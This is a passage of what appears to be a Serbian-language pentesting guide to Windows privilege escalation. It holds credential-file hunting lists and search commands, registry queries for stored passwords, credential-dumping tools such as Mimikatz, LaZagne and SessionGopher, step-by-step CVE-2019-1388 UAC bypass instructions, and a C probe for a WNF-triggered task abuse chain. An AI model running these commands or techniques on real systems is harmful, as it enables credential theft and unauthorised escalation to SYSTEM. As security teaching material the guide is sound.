%WINDIR%\repair\software, %WINDIR%\repair\security
%WINDIR%\iis6.log
%WINDIR%\system32\config\AppEvent.Evt
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\CCM\logs\*.log
%USERPROFILE%\ntuser.dat
%USERPROFILE%\LocalS~1\Tempor~1\Content.IE5\index.dat
```

#### <span class="translation-source-anchor" id="varijanta-liste-naziva-datoteka-bez-ekstenzije-password-safe"></span><span class="translation-source-anchor" id="filename-list-variant-without-the-password-safe-extension"></span>Varijanta sa listom naziva datoteka bez ekstenzije Password Safe

```bash
$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history
vnc.ini, ultravnc.ini, *vnc*
web.config
php.ini httpd.conf httpd-xampp.conf my.ini my.cnf (XAMPP, Apache, PHP)
SiteList.xml #McAfee
ConsoleHost_history.txt #PS-History
*.gpg
*.pgp
*config*.php
elasticsearch.y*ml
kibana.y*ml
*.p12
*.der
*.csr
*.cer
known_hosts
id_rsa
id_dsa
*.ovpn
anaconda-ks.cfg
hostapd.conf
rsyncd.conf
cesi.conf
supervisord.conf
tomcat-users.xml
*.kdbx
KeePass.config
Ntds.dit
SAM
SYSTEM
FreeSSHDservice.ini
access.log
error.log
server.xml
ConsoleHost_history.txt
setupinfo
setupinfo.bak
key3.db         #Firefox
key4.db         #Firefox
places.sqlite   #Firefox
"Login Data"    #Chrome
Cookies         #Chrome
Bookmarks       #Chrome
History         #Chrome
TypedURLsTime   #IE
TypedURLs       #IE
%SYSTEMDRIVE%\pagefile.sys
%WINDIR%\debug\NetSetup.log
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software, %WINDIR%\repair\security
%WINDIR%\iis6.log
%WINDIR%\system32\config\AppEvent.Evt
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\CCM\logs\*.log
%USERPROFILE%\ntuser.dat
%USERPROFILE%\LocalS~1\Tempor~1\Content.IE5\index.dat
```

Baze podataka Password Safe v3 često koriste ekstenziju `.psafe3`. Naziv datoteke koji se podudara s tim obrascem smatrajte mogućim tragom da je reč o šifrovanom trezoru; njeno prisustvo ne znači da možete da je pročitate, otključate ili upotrebite bilo koje sačuvane akreditive. Pri proveri lokacija na kojima se takve datoteke čuvaju pregledajte dostupne korisničke profile i konfigurisane korenske direktorijume za deljenje datoteka.

Dostupna KeePass `.kdbx` takođe je samo trag koji upućuje na šifrovani trezor. Za njeno otključavanje potrebni su stvarna glavna lozinka i svi konfigurisani faktori, poput datoteke ključa ili faktora naloga. Ako se tokom ovlašćene provere u nekom zapisu pronađe par LM:NT heševa, proverite navedeni nalog i da li je NT heš aktuelan i da li ga ciljna NTLM usluga prihvata pre nego što razmotrite [pass-the-hash](../ntlm/README.md#pass-the-hash). Zapis u trezoru sam po sebi ne daje prava Administrator ili SYSTEM; moraju biti ispunjeni i uslovi za pristup udaljenoj usluzi, prava naloga i svaki zaseban korak za izvršavanje preko usluge. U inventaru treba navesti putanju do trezora i da li je čitljiv, a ne ispisivati bazu podataka ili sačuvane akreditive.

Pretražite sve predložene datoteke:

```
cd C:\
dir /s/b /A:-D RDCMan.settings == *.rdg == *_history* == httpd.conf == .htpasswd == .gitconfig == .git-credentials == Dockerfile == docker-compose.yml == access_tokens.db == accessTokens.json == azureProfile.json == appcmd.exe == scclient.exe == *.gpg$ == *.pgp$ == *config*.php == elasticsearch.y*ml == kibana.y*ml == *.p12$ == *.cer$ == known_hosts == *id_rsa* == *id_dsa* == *.ovpn == tomcat-users.xml == web.config == *.kdbx == *.psafe3 == KeePass.config == Ntds.dit == SAM == SYSTEM == security == software == FreeSSHDservice.ini == sysprep.inf == sysprep.xml == *vnc*.ini == *vnc*.c*nf* == *vnc*.txt == *vnc*.xml == php.ini == https.conf == https-xampp.conf == my.ini == my.cnf == access.log == error.log == server.xml == ConsoleHost_history.txt == pagefile.sys == NetSetup.log == iis6.log == AppEvent.Evt == SecEvent.Evt == default.sav == security.sav == software.sav == system.sav == ntuser.dat == index.dat == bash.exe == wsl.exe 2>nul | findstr /v ".dll"
```

#### <span class="translation-source-anchor" id="varijanta-komande-za-pretragu-bez-dodatka-password-safe"></span><span class="translation-source-anchor" id="search-command-variant-without-the-password-safe-extension"></span>Varijanta komande za pretragu bez ekstenzije Password Safe

```
cd C:\
dir /s/b /A:-D RDCMan.settings == *.rdg == *_history* == httpd.conf == .htpasswd == .gitconfig == .git-credentials == Dockerfile == docker-compose.yml == access_tokens.db == accessTokens.json == azureProfile.json == appcmd.exe == scclient.exe == *.gpg$ == *.pgp$ == *config*.php == elasticsearch.y*ml == kibana.y*ml == *.p12$ == *.cer$ == known_hosts == *id_rsa* == *id_dsa* == *.ovpn == tomcat-users.xml == web.config == *.kdbx == KeePass.config == Ntds.dit == SAM == SYSTEM == security == software == FreeSSHDservice.ini == sysprep.inf == sysprep.xml == *vnc*.ini == *vnc*.c*nf* == *vnc*.txt == *vnc*.xml == php.ini == https.conf == https-xampp.conf == my.ini == my.cnf == access.log == error.log == server.xml == ConsoleHost_history.txt == pagefile.sys == NetSetup.log == iis6.log == AppEvent.Evt == SecEvent.Evt == default.sav == security.sav == software.sav == system.sav == ntuser.dat == index.dat == bash.exe == wsl.exe 2>nul | findstr /v ".dll"
```

```
Get-Childitem –Path C:\ -Include *unattend*,*sysprep* -File -Recurse -ErrorAction SilentlyContinue | where {($_.Name -like "*.xml" -or $_.Name -like "*.txt" -or $_.Name -like "*.ini")}
```

### <span class="translation-source-anchor" id="akreditivi-u-korpi-za-otpatke"></span><span class="translation-source-anchor" id="credentials-in-the-recyclebin"></span>Akreditivi u RecycleBin-u

Proverite i Korpu za otpatke da biste u njoj potražili akreditive.

Pregledajte dostupne stavke Korpe za otpatke u potrazi za obrisanim rezervnim kopijama i arhivama konfiguracije, kao i datotekama čiji nazivi izričito pominju akreditive. Korisna rezervna kopija tipa `.7z`, `.zip` ili `.rar` može biti stara mesecima i imati sasvim običan naziv datoteke. Windows čuva prvobitnu putanju i vreme brisanja u zapisu `$I`, a obrisanu datoteku kao odgovarajuću stavku `$R`; pre otvaranja arhive proverite metapodatke i pravo čitanja trenutnog identiteta. Vidljivost zavisi od volumena, korisničkog SID-a i dozvola za datoteke, pa prazan spisak ne dokazuje da ne postoji rezervna kopija koja se može oporaviti. Naziv arhive smatrajte razlogom za proveru, a ne dokazom da ona sadrži važeću tajnu.

Dostupna obrisana stavka `.pfx` može biti i trag povezan sa **potpisivanjem koda**. Ako sadrži dostupan privatni ključ, taj ključ može da potpiše izmenjenu PowerShell skriptu; [PowerShell zahteva sertifikat za potpisivanje koda sa privatnim ključem](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/set-authenticodesignature), a [AppLocker pravila za izdavače proveravaju identitet potpisnika i opseg pravila](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/understanding-the-publisher-rule-condition-in-applocker). Izvršavanje pod drugim nalogom zahteva da trenutni identitet može da izmeni upravo tu skriptu, da važeće pravilo prihvata dobijeni potpis za skriptu i ciljni nalog i da je planirani zadatak ili drugi proces sa višim privilegijama zaista pokreće. Sam naziv datoteke `.pfx`, subjekt sertifikata ili skripta u koju se može pisati ne potvrđuju da je ceo lanac moguć. Pre otvaranja materijala privatnog ključa ili pokretanja zadatka proverite metapodatke, ACL-ove, pravila i planiranu komandu.

Pregledajte i dostupne baze podataka profila klijenata za razmenu poruka, beleške i primljene datoteke u potrazi za tragovima o akreditivima. Izvezeni BitLocker ključ za oporavak može biti sačuvan kao HTML ili TXT, ponekad unutar imenovane arhive rezervne kopije. Takav materijal može omogućiti pristup zasebnom šifrovanom volumenu sa podacima koji sadrži starije rezervne kopije; pregledajte volumen i arhivu samo kada imate ovlašćenje za pristup. Ako rezervna kopija sadrži `NTDS.dit`, za oporavak domenskih akreditiva van sistema potrebna je i odgovarajuća košnica registra `SYSTEM`, kao što je opisano u [postupku za rezervne kopije i privilegovane grupe](../active-directory-methodology/privileged-groups-and-token-privileges.md). Sami nazivi datoteka i zaključan volumen ne potvrđuju da postoje upotrebljiv ključ za oporavak ili rezervna kopija domena.

Za **oporavak lozinki** sačuvanih u više programa možete koristiti: [http://www.nirsoft.net/password_recovery_tools.html](http://www.nirsoft.net/password_recovery_tools.html)

### <span class="translation-source-anchor" id="inside-the-registry"></span>Unutar registra

**Drugi mogući ključevi registra koji sadrže akreditive**

```bash
reg query "HKCU\Software\ORL\WinVNC3\Password"
reg query "HKLM\SYSTEM\CurrentControlSet\Services\SNMP" /s
reg query "HKCU\Software\TightVNC\Server"
reg query "HKCU\Software\OpenSSH\Agent\Key"
```

[**Izvucite openssh ključeve iz registra.**](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/)

### <span class="translation-source-anchor" id="browsers-history"></span>Istorija pregledača

Proverite da li postoje baze podataka u kojima se čuvaju lozinke iz **Chrome-a ili Firefox-a**.\
Proverite da li postoje baze podataka u kojima se čuvaju lozinke iz **Chrome-a, Edge-a ili Firefox-a**.\
Proverite i istoriju, obeleživače i omiljene stranice u pregledačima, jer se možda tamo **čuvaju lozinke**.

Za konvencionalni **Default** profil trenutnog korisnika u Edge-u, `Login Data` nalazi se ispod `%LOCALAPPDATA%\Microsoft\Edge\User Data\Default`, dok je `Local State` u njegovom nadređenom direktorijumu `User Data`. [Microsoft dokumentuje lokaciju podrazumevanog profila](https://learn.microsoft.com/en-us/deployedge/edge-learnmore-create-user-directory-vars); drugi profil ili politika `UserDataDir` mogu je promeniti. Samo postojanje datoteka predstavlja trag ka skladištu akreditiva: potvrdite da su datoteke čitljive, da je dostupan DPAPI kontekst odgovarajućeg korisnika ili drugi odobreni materijal za ključeve i da li sačuvana prijava pripada nalogu sa višim privilegijama. Za nabrajanje putanja nije neophodno otvarati bazu podataka niti ispisivati dešifrovane lozinke.

Za Firefox, [Mozilla dokumentuje](https://support.mozilla.org/en-US/kb/recovering-important-data-from-an-old-profile) da su `key4.db` i `logins.json` u profilu uparene datoteke za ključ i šifrovane prijave. Njihovo postojanje je samo trag: pre nego što zaključite da su akreditivi upotrebljivi, proverite da li su obe datoteke čitljive, da li postoje sačuvani unosi i da li Primary Password štiti ključ. Ako oporavljeni akreditiv pripada domenskom nalogu, zasebno proverite efektivna prava tog naloga za kontrolu grupe i [prava za čitanje ili dešifrovanje LAPS lozinke](../active-directory-methodology/laps.md); sami artefakti pregledača ne potvrđuju put do administratorskih privilegija.

Alati za izvlačenje lozinki iz pregledača:

- Mimikatz: `dpapi::chrome`
- [**SharpWeb**](https://github.com/djhohnstein/SharpWeb)
- [**SharpChromium**](https://github.com/djhohnstein/SharpChromium)
- [**SharpDPAPI**](https://github.com/GhostPack/SharpDPAPI)

### <span class="translation-source-anchor" id="com-dll-overwriting"></span>**Prepisivanje COM DLL-ova**

**Component Object Model (COM)** je tehnologija ugrađena u operativni sistem Windows koja omogućava **međusobnu komunikaciju** softverskih komponenti napisanih na različitim jezicima. Svaka COM komponenta je **identifikovana ID-om klase (CLSID)**, a funkcionalnost izlaže kroz jedan ili više interfejsa, identifikovanih ID-ovima interfejsa (IID).

COM klase i interfejsi definisani su u registru, pod **HKEY\CLASSES\ROOT\CLSID** i **HKEY\CLASSES\ROOT\Interface**, tim redom. Ovaj registar nastaje spajanjem **HKEY\LOCAL\MACHINE\Software\Classes** + **HKEY\CURRENT\USER\Software\Classes** = **HKEY\CLASSES\ROOT.**

Unutar CLSID-ova u ovom registru nalazi se podređeni ključ **InProcServer32**, koji sadrži **podrazumevanu vrednost** koja upućuje na **DLL** i vrednost nazvanu **ThreadingModel**, koja može biti **Apartment** (jedna nit), **Free** (više niti), **Both** (jedna ili više niti) ili **Neutral** (nezavisno od niti).

![Istorija pregledača - prepisivanje COM DLL-ova: Unutar CLSID-ova u ovom registru nalazi se podređeni ključ InProcServer32, koji sadrži podrazumevanu vrednost koja upućuje na DLL i vrednost...](<../../images/image (729).png>)

U suštini, ako možete da **prepišete bilo koji od DLL-ova** koji će biti izvršeni, mogli biste da **povećate privilegije** ako taj DLL bude izvršio drugi korisnik.

Da biste saznali kako napadači koriste COM Hijacking kao mehanizam za održavanje pristupa, pogledajte:


{{#ref}}
com-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="општа-претрага-лозинки-у-датотекама-и-регистру"></span><span class="translation-source-anchor" id="generic-password-search-in-files-and-registry"></span>**Opšta pretraga lozinki u datotekama i registru**

**Pretraga sadržaja datoteka**

```bash
cd C:\ & findstr /SI /M "password" *.xml *.ini *.txt
findstr /si password *.xml *.ini *.txt *.config
findstr /spin "password" *.*
```

**Pretraga datoteke sa određenim imenom**

```bash
dir /S /B *pass*.txt == *pass*.xml == *pass*.ini == *cred* == *vnc* == *.config*
where /R C:\ user.txt
where /R C:\ *.ini
```

**Pretražite registar za nazivima ključeva i lozinkama**

```bash
REG QUERY HKLM /F "password" /t REG_SZ /S /K
REG QUERY HKCU /F "password" /t REG_SZ /S /K
REG QUERY HKLM /F "password" /t REG_SZ /S /d
REG QUERY HKCU /F "password" /t REG_SZ /S /d
```

### <span class="translation-source-anchor" id="alatke-koje-traže-lozinke"></span><span class="translation-source-anchor" id="tools-that-search-for-passwords"></span>Alati koji traže lozinke

[**MSF-Credentials Plugin**](https://github.com/carlospolop/MSF-Credentials) **je msf** dodatak. Napravio sam ovaj dodatak da **automatski izvršava svaki metasploit POST modul koji traži akreditive** na sistemu žrtve.\
[**Winpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) automatski pretražuje sve datoteke koje sadrže lozinke pomenute na ovoj stranici.\
[**Lazagne**](https://github.com/AlessandroZ/LaZagne) je još jedan odličan alat za izvlačenje lozinki iz sistema.

Alat [**SessionGopher**](https://github.com/Arvanaghi/SessionGopher) traži **sesije**, **korisnička imena** i **lozinke** koje čuva nekoliko alata koji te podatke čuvaju u nešifrovanom tekstu (PuTTY, WinSCP, FileZilla, SuperPuTTY i RDP).

```bash
Import-Module path\to\SessionGopher.ps1;
Invoke-SessionGopher -Thorough
Invoke-SessionGopher -AllDomain -o
Invoke-SessionGopher -AllDomain -u domain.com\adm-arvanaghi -p s3cr3tP@ss
```

## <span class="translation-source-anchor" id="leaked-handlers"></span>Procureli handle-ovi

Zamislite da **proces koji radi kao SYSTEM otvori novi proces** (`OpenProcess()`) sa **punim pristupom**. Isti proces **takođe kreira novi proces** (`CreateProcess()`) **sa niskim privilegijama, ali koji nasleđuje sve otvorene handle-ove glavnog procesa**.\
Zatim, ako imate **pun pristup procesu sa niskim privilegijama**, možete preuzeti **otvoreni handle za kreirani privilegovani proces** pomoću `OpenProcess()` i **ubaciti shellcode**.\
[Pročitajte ovaj primer za više informacija o tome **kako otkriti i iskoristiti ovu ranjivost**.](leaked-handle-exploitation.md)\
[Pročitajte ovaj **drugi članak za potpunije objašnjenje kako testirati i zloupotrebiti više otvorenih handle-ova procesa i niti nasleđenih uz različite nivoe dozvola (ne samo pun pristup)**](http://dronesec.pw/blog/2019/08/22/exploiting-leaked-process-and-thread-handles/).

## <span class="translation-source-anchor" id="named-pipe-client-impersonation"></span>Lažno predstavljanje kao klijent imenovane cevi

Segmenti deljene memorije, poznati kao **cevi**, omogućavaju komunikaciju između procesa i prenos podataka.

Windows pruža funkciju pod nazivom **imenovane cevi**, koja omogućava nepovezanim procesima da dele podatke, čak i preko različitih mreža. To liči na arhitekturu klijent/server, sa ulogama definisanim kao **server imenovane cevi** i **klijent imenovane cevi**.

Kada **klijent** šalje podatke kroz cev, **server** koji je postavio cev može da **preuzme identitet** **klijenta**, pod uslovom da ima potrebna **SeImpersonate** prava. Ako otkrijete **privilegovani proces** koji komunicira putem cevi koju možete da oponašate, možete da **steknete više privilegije** preuzimanjem identiteta tog procesa čim stupi u interakciju sa cevi koju ste postavili. Uputstva za izvođenje takvog napada možete pronaći [**ovde**](named-pipe-client-impersonation.md) i [**ovde**](#from-high-integrity-to-system).

Takođe, sledeći alat omogućava **presretanje komunikacije putem imenovane cevi pomoću alata kao što je burp:** [**https://github.com/gabriel-sztejnworcel/pipe-intercept**](https://github.com/gabriel-sztejnworcel/pipe-intercept) **a ovaj alat omogućava da izlistate i pregledate sve cevi kako biste pronašli načine za eskalaciju privilegija** [**https://github.com/cyberark/PipeViewer**](https://github.com/cyberark/PipeViewer)

## <span class="translation-source-anchor" id="telephony-tapsrv-remote-dword-write-to-rce"></span>Telephony tapsrv: udaljeni DWORD upis koji vodi do RCE-a

Servis Telephony (TapiSrv) u serverskom režimu izlaže `\\pipe\\tapsrv` (MS-TRP). Udaljeni autentifikovani klijent može da zloupotrebi putanju asinhronih događaja zasnovanu na mailslot mehanizmu kako bi `ClientAttach` pretvorio u proizvoljan **upis od 4 bajta** u bilo koju postojeću datoteku u koju `NETWORK SERVICE` može da piše, a zatim stekao administratorska prava za Telephony i učitao proizvoljnu DLL biblioteku u kontekstu servisa. Ceo postupak:

- `ClientAttach` sa `pszDomainUser` postavljenim na postojeću putanju na koju je moguće pisati → servis je otvara pomoću `CreateFileW(..., OPEN_EXISTING)` i koristi je za upise asinhronih događaja.
- Svaki događaj upisuje `InitContext`, koji napadač kontroliše, iz `Initialize` u taj handle. Registrujte aplikaciju za liniju pomoću `LRegisterRequestRecipient` (`Req_Func 61`), pokrenite `TRequestMakeCall` (`Req_Func 121`), preuzmite događaj pomoću `GetAsyncEvents` (`Req_Func 0`), a zatim poništite registraciju ili zaustavite aplikaciju da biste ponovili determinističke upise.
- Dodajte sebe u `[TapiAdministrators]` u `C:\Windows\TAPI\tsec.ini`, ponovo se povežite, a zatim pozovite `GetUIDllName` sa proizvoljnom putanjom do DLL biblioteke da biste izvršili `TSPI_providerUIIdentify` kao `NETWORK SERVICE`.

Više detalja:

{{#ref}}
telephony-tapsrv-arbitrary-dword-write-to-rce.md
{{#endref}}

## <span class="translation-source-anchor" id="misc"></span>Razno

### <span class="translation-source-anchor" id="ekstenzije-datoteka-koje-mogu-da-izvršavaju-sadržaj-u-windows-u"></span><span class="translation-source-anchor" id="file-extensions-that-could-execute-stuff-in-windows"></span>Ekstenzije datoteka koje mogu da pokrenu sadržaj u Windows-u

Pogledajte stranicu **[https://filesec.io/](https://filesec.io/)**

### <span class="translation-source-anchor" id="zloupotreba-protocol-handler-a--shellexecute-preko-markdown-renderera"></span><span class="translation-source-anchor" id="protocol-handler--shellexecute-abuse-via-markdown-renderers"></span>Zloupotreba rukovalaca protokola / ShellExecute putem Markdown renderera

Markdown linkovi na koje može da se klikne, a koji se prosleđuju funkciji `ShellExecuteExW`, mogu da aktiviraju opasne URI rukovaoce (`file:`, `ms-appinstaller:` ili bilo koju registrovanu šemu) i izvrše datoteke koje napadač kontroliše u kontekstu trenutnog korisnika. Pogledajte:

{{#ref}}
../protocol-handler-shell-execute-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="praćenje-komandnih-linija-u-potrazi-za-lozinkama"></span><span class="translation-source-anchor" id="monitoring-command-lines-for-passwords"></span>**Praćenje komandnih linija radi pronalaženja lozinki**

Kada dobijete shell sa pravima korisnika, možda postoje zakazani zadaci ili drugi procesi koji se izvršavaju i **prosleđuju akreditive u komandnoj liniji**. Skripta ispod beleži komandne linije procesa svake dve sekunde i poredi trenutno stanje sa prethodnim, prikazujući sve razlike.

```bash
while($true)
{
  $process = Get-WmiObject Win32_Process | Select-Object CommandLine
  Start-Sleep 1
  $process2 = Get-WmiObject Win32_Process | Select-Object CommandLine
  Compare-Object -ReferenceObject $process -DifferenceObject $process2
}
```

## <span class="translation-source-anchor" id="stealing-passwords-from-processes"></span>Krađa lozinki iz procesa

## <span class="translation-source-anchor" id="od-korisnika-sa-niskim-privilegijama-do-ntauthority-system-cve-2019-1388--uac-bypass"></span><span class="translation-source-anchor" id="from-low-priv-user-to-ntauthority-system-cve-2019-1388--uac-bypass"></span>Od korisnika sa niskim privilegijama do NT\AUTHORITY SYSTEM (CVE-2019-1388) / Zaobilaženje UAC-a

Ako imate pristup grafičkom interfejsu (preko konzole ili RDP-a) i UAC je omogućen, u nekim verzijama Microsoft Windows-a moguće je pokrenuti terminal ili bilo koji drugi proces kao "NT\AUTHORITY SYSTEM" iz naloga korisnika bez privilegija.

Ova ranjivost omogućava istovremeno povećanje privilegija i zaobilaženje UAC-a. Pored toga, nije potrebno ništa instalirati, a binarni fajl koji se koristi tokom postupka potpisao je i izdao Microsoft.

Neki od pogođenih sistema su sledeći:

```
SERVER
======

Windows 2008r2	7601	** link OPENED AS SYSTEM **
Windows 2012r2	9600	** link OPENED AS SYSTEM **
Windows 2016	14393	** link OPENED AS SYSTEM **
Windows 2019	17763	link NOT opened


WORKSTATION
===========

Windows 7 SP1	7601	** link OPENED AS SYSTEM **
Windows 8		9200	** link OPENED AS SYSTEM **
Windows 8.1		9600	** link OPENED AS SYSTEM **
Windows 10 1511	10240	** link OPENED AS SYSTEM **
Windows 10 1607	14393	** link OPENED AS SYSTEM **
Windows 10 1703	15063	link NOT opened
Windows 10 1709	16299	link NOT opened
```

Da bi se iskoristila ova ranjivost, neophodno je izvršiti sledeće korake:

```
1) Right click on the HHUPD.EXE file and run it as Administrator.

2) When the UAC prompt appears, select "Show more details".

3) Click "Show publisher certificate information".

4) If the system is vulnerable, when clicking on the "Issued by" URL link, the default web browser may appear.

5) Wait for the site to load completely and select "Save as" to bring up an explorer.exe window.

6) In the address path of the explorer window, enter cmd.exe, powershell.exe or any other interactive process.

7) You now will have an "NT\AUTHORITY SYSTEM" command prompt.

8) Remember to cancel setup and the UAC prompt to return to your desktop.
```

Sve potrebne datoteke i informacije nalaze se u sledećem GitHub repozitorijumu:

https://github.com/jas502n/CVE-2019-1388<sup>[[35]](#references)</sup>

## <span class="translation-source-anchor" id="od-administrator-medium-do-high-integrity-level--uac-bypass"></span><span class="translation-source-anchor" id="from-administrator-medium-to-high-integrity-level--uac-bypass"></span>Od srednjeg do visokog nivoa integriteta administratora / zaobilaženje UAC-a

Pročitajte ovo da biste **saznali više o nivoima integriteta**:


{{#ref}}
integrity-levels.md
{{#endref}}

Zatim **pročitajte ovo da biste saznali više o UAC-u i zaobilaženju UAC-a:**


{{#ref}}
../authentication-credentials-uac-and-efs/uac-user-account-control.md
{{#endref}}

## <span class="translation-source-anchor" id="junction-i-direktorijuma-za-otpremanje-unutar-direktorijuma-koji-se-poslužuje"></span><span class="translation-source-anchor" id="upload-directory-junctions-into-a-served-root"></span>Preusmeravanje direktorijuma za otpremanje pomoću NTFS spojeva u korenski direktorijum koji opslužuje veb-server

Aplikacija može da napravi poddirektorijum za otpremanje čije je ime predvidljivo, upiše u njega datoteku pod imenom koje zadaje pozivalac, a zatim obradi tu datoteku. Ako korisnik s malim privilegijama može da ukloni taj poddirektorijum i zameni ga NTFS spojem pre nego što server upiše datoteku, upis može da prati spoj do direktorijuma koji opslužuje veb-server. Skripta smeštena tamo može da se izvrši pod identitetom veb-servisa ako server izvršava datoteke tog tipa. Ovo je mogućnost proizvoljnog upisa specifična za aplikaciju; direktorijum za otpremanje u koji je moguć upis ili postojeći spoj sami po sebi to ne dokazuju.

Proverite tačan način formiranja putanje i trenutak upisa u rukovaocu otpremanjem, efektivne dozvole korisnika za brisanje i kreiranje u tom poddirektorijumu, efektivne ACL-ove odredišta, da li proces koji upisuje datoteku prati tačke preusmeravanja i da li veb-server izvršava datoteke na tom odredištu. Odvojeno potvrdite identitet procesa koji upisuje datoteku i identitet procesa veb-servera. Pasivno prikupljanje podataka može da pokaže ACL-ove direktorijuma i metapodatke o tačkama preusmeravanja, ali ne može da utvrdi ponašanje rukovaoca niti da li će do buduće zamene direktorijuma spojem doći. Ako se izvršavanje odvija pod servisnim nalogom, proverite **stvarni token procesa** pre nego što razmotrite bilo koji zaseban način iskorišćavanja privilegija tokena.

## <span class="translation-source-anchor" id="čišćenje-privilegovanog-zakazanog-zadatka-pokrenuto-preko-wnf-a"></span><span class="translation-source-anchor" id="wnf-triggered-privileged-scheduled-task-cleanup"></span>Čišćenje koje obavlja privilegovani zakazani zadatak pokrenut WNF-om

Zakazani zadatak koji ne dozvoljava ručno pokretanje ipak može da ima okidač dostupan korisnicima bez privilegija. Kada proveravate privilegovani zadatak, izvezite njegov XML i pregledajte **sve** okidače, kao i DACL zadatka, njegov identitet za izvršavanje i radnju. Konkretno, `WnfStateChangeTrigger` označava stanje Windows Notification Facility (WNF); ako to stanje, na koje se primenjuju bezbednosne dozvole, dozvoljava trenutnom korisniku da objavi ažuriranje, korisnik može posredno da pokrene zadatak pod identitetom koji mu je dodeljen uprkos `<AllowStartOnDemand>false</AllowStartOnDemand>`.<sup>[[43]](#references)</sup>

Na primer, Recall zadatak `\Microsoft\Windows\WindowsAI\Recall\PolicyConfiguration` izvršavao se kao SYSTEM, prihvatao je ažuriranja WNF stanja `7508BCA32C079E41` od standardnog korisnika, a zatim proveravao `%LOCALAPPDATA%\CoreAIPlatform.00\UKP\{GUID}` čak i kada je Recall bio onemogućen.<sup>[[43]](#references)</sup>

```powershell
schtasks /query /tn "<TASK>" /xml > task.xml
Select-String -Path .\task.xml -Pattern 'WnfStateChangeTrigger|StateName|UserId|ClassId|AllowStartOnDemand'
```

Da biste proverili dostupnost, razrešite `ZwUpdateWnfStateData` iz `ntdll.dll`, pošaljite prazno ažuriranje za naziv stanja od osam bajtova i uporedite povratni status sa podacima o poslednjem izvršavanju zadatka ili aktivnošću u Procmon-u. Sledeća skraćena proba koristi niz bajtova iz primera zadatka Recall; zamenite ga bajtovima izvezenim za zadatak koji se testira.<sup>[[43]](#references)</sup>

```c
#include <windows.h>
#include <winternl.h>
typedef NTSTATUS (WINAPI *UpdateWnf)(PVOID,PVOID,ULONG,PVOID,PVOID,PVOID,ULONG);
int main(void) {
    unsigned char stateName[8] = {0x75,0x08,0xBC,0xA3,0x2C,0x07,0x9e,0x41};
    HMODULE ntdll = LoadLibraryW(L"ntdll.dll");
    UpdateWnf update = (UpdateWnf)GetProcAddress(ntdll, "ZwUpdateWnfStateData");
    if (!update) return 1;
    return update(stateName, NULL, 0, NULL, NULL, NULL, 0) < 0;
}
```

### <span class="translation-source-anchor" id="pretvaranje-rekurzivnog-čišćenja-u-privilegovano-brisanje"></span><span class="translation-source-anchor" id="turning-recursive-cleanup-into-privileged-deletion"></span>Pretvaranje rekurzivnog čišćenja u brisanje sa privilegijama

Koristan mehanizam nije samo okidač, već rutina za čišćenje sa privilegijama koja prihvata direktorijum pod kontrolom napadača. Pratite operaciju od nabrajanja do konačne izmene: otkrivanje profila i sesija, izbor potomaka pomoću džoker-znaka, `SHCreateItemFromParsingName` i `IFileOperation::DeleteItem` snažni su pokazatelji da će se kroz prethodno proverenu putanju kasnije prolaziti rekurzivno. Ako se potomci ne otvaraju u odnosu na pouzdane deskriptore direktorijuma i ne proveravaju pre brisanja, napadač može da promeni razrešavanje putanje između nabrajanja i upotrebe.<sup>[[43]](#references)</sup>

Uparite WNF okidač sa [zamenom pomoću oplock mehanizma, junction veze i simboličke veze Object Manager-a](#from-folder-contents-delete-to-system-eop) opisanom u nastavku: oplock zaustavlja rutinu za čišćenje nakon što izabere legitimnog potomka, dok se nadređeni direktorijum u koji se može pisati zamenjuje tako da nastavljeno brisanje sa privilegijama preko `\RPC Control` razrešava putanju do zaštićenog cilja. U lancu napada na Recall to je dovelo do brisanja `C:\Config.Msi` sa privilegijama naloga SYSTEM, što je bilo neophodno za dokumentovanu tehniku vraćanja MSI instalacije na prethodno stanje.<sup>[[31]](#references)[[43]](#references)</sup>

### <span class="translation-source-anchor" id="ugnježdeni-potomci-zaobilaze-površne-ispravke-reparse-tačaka"></span><span class="translation-source-anchor" id="nested-descendants-bypass-shallow-reparse-point-fixes"></span>Ugnježđeni potomci zaobilaze površne ispravke za reparse point

Provera samo korena pod kontrolom napadača i njegovog neposrednog potomka ne obezbeđuje rekurzivno brisanje zasnovano na putanjama. Ostavite te proverene objekte legitimnim, a zamenu pomoću junction veze i oplock mehanizma premestite u još jednog potomka ispod njih; `IFileOperation::DeleteItem` na kraju stiže do neproverenog potomka i prati njegov novi cilj. CVE-2026-20941 nastao je upravo zbog ove vrste nepotpune ispravke: prvi patch za Recall proveravao je `UKP` i direktorijum čije ime ima oblik GUID-a, ali je zadržao staru operaciju rekurzivnog brisanja.<sup>[[43]](#references)</sup>

Bezbedan obrazac je da se **svaki potomak** otvori u odnosu na već pouzdan deskriptor direktorijuma, da se pribavi i proveri konačno razrešena putanja ili objekat, pa da se nalog za brisanje primeni na taj provereni deskriptor. Nemojte proveriti prefiks pa se zatim vratiti na rekurzivno brisanje zasnovano na putanjama. Pri pregledu patch-a proverite i strukture na stvarnom mestu poziva: u ovom slučaju, pregled `OBJECT_ATTRIBUTES` tokom izvršavanja na `NtCreateFile` pokazao je da `RootDirectory` nije null i da je ime `{GUID}\\secure_file.lock` relativno, čime je opovrgnut obmanjujući izlaz dekompajlera koji je ukazivao na drugi mehanizam `FILE_DELETE_ON_CLOSE`.<sup>[[43]](#references)</sup>

## <span class="translation-source-anchor" id="od-proizvoljnog-brisanjapomeranjapreimenovanja-direktorijuma-do-system-eop"></span><span class="translation-source-anchor" id="from-arbitrary-folder-deletemoverename-to-system-eop"></span>Od proizvoljnog brisanja, premeštanja ili preimenovanja fascikle do eskalacije privilegija na SYSTEM

